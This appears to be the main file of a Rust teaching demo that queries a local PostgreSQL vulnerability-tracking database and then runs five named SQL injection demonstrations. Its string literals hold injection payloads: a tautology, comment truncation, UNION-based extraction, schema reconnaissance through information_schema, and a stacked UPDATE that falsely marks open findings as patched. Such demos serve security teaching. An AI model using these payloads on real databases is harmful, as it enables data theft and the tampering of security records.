mod injections;
mod queries;

use postgres::{Client, Error, NoTls};

fn main() -> Result<(), Error> {
    let conn_str =
        "host=127.0.0.1 port=5432 dbname=vuln_assets_db user=postgres password=your_passwd";
    let mut client = Client::connect(conn_str, NoTls)?;

    queries::print_open_critical_findings(&mut client)?;
    queries::find_assets_by_severity(&mut client, "critical")?;
    queries::print_department_stats(&mut client)?;
    queries::print_high_risk_departments(&mut client)?;
    queries::print_server_software_map(&mut client)?;

    injections::demo_injection_1_tautology(&mut client, "low' OR '1'='1")?;
    injections::demo_injection_2_comment(&mut client, "srv-db-01'--")?;
    injections::demo_injection_3_union_departments(
        &mut client,
        "' UNION SELECT code, name FROM departments --",
    )?;
    injections::demo_injection_4_schema_recon(
        &mut client,
        "' UNION SELECT table_name, table_type FROM information_schema.tables \
         WHERE table_schema = 'public' --",
    )?;
    injections::demo_injection_5_stacked_update(
        &mut client,
        "srv-web-01'; UPDATE findings SET status = 'patched' WHERE status = 'open'; --",
    )?;

    Ok(())
}
